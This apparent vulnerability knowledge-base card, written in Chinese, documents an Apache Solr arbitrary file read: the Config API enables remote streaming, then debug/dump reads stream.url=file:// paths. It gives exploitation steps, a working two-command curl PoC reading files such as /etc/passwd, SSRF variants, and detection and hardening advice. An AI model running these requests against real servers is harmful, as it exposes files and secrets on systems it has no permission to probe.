---
id: web-java-component-solr-remote-streaming-debug-dump-file-read
title: Apache Solr 全版本任意文件读取：Config API 开 enableRemoteStreaming 后经 debug/dump 的 stream.url 读文件
type: scenario
domain: web
path: web/java/component
technique: solr-remote-streaming-debug-dump-file-read
tags:
- solr
- java
- arbitrary-file-read
- config-api
- remote-streaming
- debug-dump
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: 全版本（原文称官方拒绝修复）
verification:
  verified_by: verifier-V934
  verified_at: '2026-11-17T23:15:55+08:00'
  notes: 已对照原文 2.10 节核对：POC 与卡片完全一致——POST /solr/db/config set-property requestDispatcher.requestParsers.enableRemoteStreaming=true，再 curl '/solr/db/debug/dump?param=ContentStreams' -F stream.url=file:///C:/a.txt；原文标题『全版本任意文件读取(官方拒绝修复)』，并以 8.8.0 最新版演示，卡片 affected_versions 按原文标『全版本（原文称官方拒绝修复）』。dedup_review 成立：既有 web-java-component-solr-dumprequesthandler-file-read 走 CVE-2024-45216 :/admin/info/key 认证绕过路径，全文未提 enableRemoteStreaming/Config API 前置（已 grep 确认），本卡为 Config API 打开远程流的独立触发链，append_scenario 差异点属实。原文复现图为外部图床，卡片未声称本地复跑。
url: /docs/web/java/component/web-java-component-solr-remote-streaming-debug-dump-file-read/
draft: false
kb_aliases:
- Solr enableRemoteStreaming
- Solr debug dump 文件读取
- processor=debug&stream.url
- Solr 官方拒绝修复文件读取
---

## 一句话结论

默认未授权的 Solr 允许通过 Config API 修改运行配置：先 `POST /solr/<core>/config` 设置 `requestDispatcher.requestParsers.enableRemoteStreaming=true`，再向 `/solr/<core>/debug/dump?param=ContentStreams` 发送 multipart 参数 `stream.url=file:///C:/a.txt`，DumpRequestHandler 会把该 URL 内容读出并在响应中回显，从而读取 Solr 进程可读的任意文件；原文称该问题在所有版本存在且官方拒绝修复（属于配置功能被未授权调用滥用）。

## 原理

- `requestDispatcher.requestParsers.enableRemoteStreaming` 控制请求解析器是否允许 `stream.url`/`stream.body` 等“远程流”参数；默认关闭，但 Solr 的 Config API 默认未授权且允许修改该属性（`set-property`）。
- DumpRequestHandler（`/debug/dump`）是调试用 handler，会把请求参数、ContentStreams 等转储到响应；当请求带 `stream.url` 时，它会按该 URL 打开流并把内容放进 `streams[].stream` 返回。
- Java 的 URL 流支持 `file://` 协议，因此 `stream.url=file:///C:/a.txt`（Linux 为 `file:///etc/passwd`）会读取本地文件；只要 Solr 进程对文件有读权限即可。
- 由于第一步是“修改配置”而非漏洞利用，官方将其视为配置/安全加固问题拒绝修复；未启用认证的默认安装因此长期暴露。原文标题注明“全版本任意文件读取（官方拒绝修复）”。

## 触发条件

- Solr 的 Config API `/solr/<core>/config` 可达且未授权（默认安装常见）。
- `/solr/<core>/debug/dump` handler 未被移除/禁用。
- Solr 进程对目标文件有读权限。
- 目标允许通过 Config API 修改 `requestDispatcher.requestParsers.enableRemoteStreaming`（默认允许）。

## 利用步骤

1. 枚举 core/collection 名称（`/solr/admin/cores` 或常见默认名）。
2. 用 Config API 打开远程流：`POST /solr/<core>/config`，body `{"set-property":{"requestDispatcher.requestParsers.enableRemoteStreaming":true}}`。
3. 向 `/solr/<core>/debug/dump?param=ContentStreams` 发送 multipart 请求，字段 `stream.url=file:///<目标文件>`。
4. 从响应 JSON 的 `streams[].stream` 读取文件内容。
5. 读取敏感文件（配置、密钥、系统文件）后进一步利用；测试后可用 `set-property` 恢复为 false。

## PoC

```bash
# 1) 打开 enableRemoteStreaming
curl -d '{  "set-property" : {"requestDispatcher.requestParsers.enableRemoteStreaming":true}}' \
  http://<target>:8983/solr/db/config -H 'Content-type:application/json'

# 2) 读取本地文件
curl "http://<target>:8983/solr/db/debug/dump?param=ContentStreams" \
  -F "stream.url=file:///C:/a.txt"
```

Linux 目标可用 `file:///etc/passwd`；读取结果出现在响应 `streams` 数组中。原文按“第一步/第二步”复现并展示文件内容，未给出 Solr 具体版本（称全版本、官方拒绝修复）。

## 变体与关联

- 变体：`stream.url` 也可指向内网 HTTP（SSRF）；`stream.body` 可向请求注入内容；结合 `enableStreamBody` 等属性。
- 关联：`[[web-java-component-solr-dumprequesthandler-file-read]]`（同一 DumpRequestHandler 的 `stream.url` 文件读取，但走 CVE-2024-45216 的 `:/admin/info/key` 认证绕过路径，未提及本卡的 Config API 前置开关）、`[[web-java-component-solr-cve-2017-3163-replication-filecontent-path-traversal]]`（另一条文件读取路径）。
- 边界：Config API 有认证/禁用、debug handler 被移除或 `enableRemoteStreaming` 被策略锁定时失效；只能读 Solr 用户权限内文件；原文未给出版本号，`affected_versions` 按原文“全版本”标注。

## 检测与防御

- 检测：`POST /solr/*/config` 修改 `requestDispatcher.requestParsers.enableRemoteStreaming`；随后 `/debug/dump` 带 `stream.url`（尤其 `file://`）的请求；响应 `handler` 为 DumpRequestHandler 并包含文件内容。
- 修复/加固：为 Config API 与所有 Solr 端点启用认证并限制来源；从生产配置移除/禁用 `debug/dump` handler；用 `rule-based authorization` 或反向代理禁止修改 `enableRemoteStreaming`；升级不能修复（官方不认为有漏洞），必须靠配置与网络隔离。
- 运行时：监控 `stream.url` 含 `file://`、`jar:`、内网地址的请求；Solr 以低权限用户运行，限制可读文件。
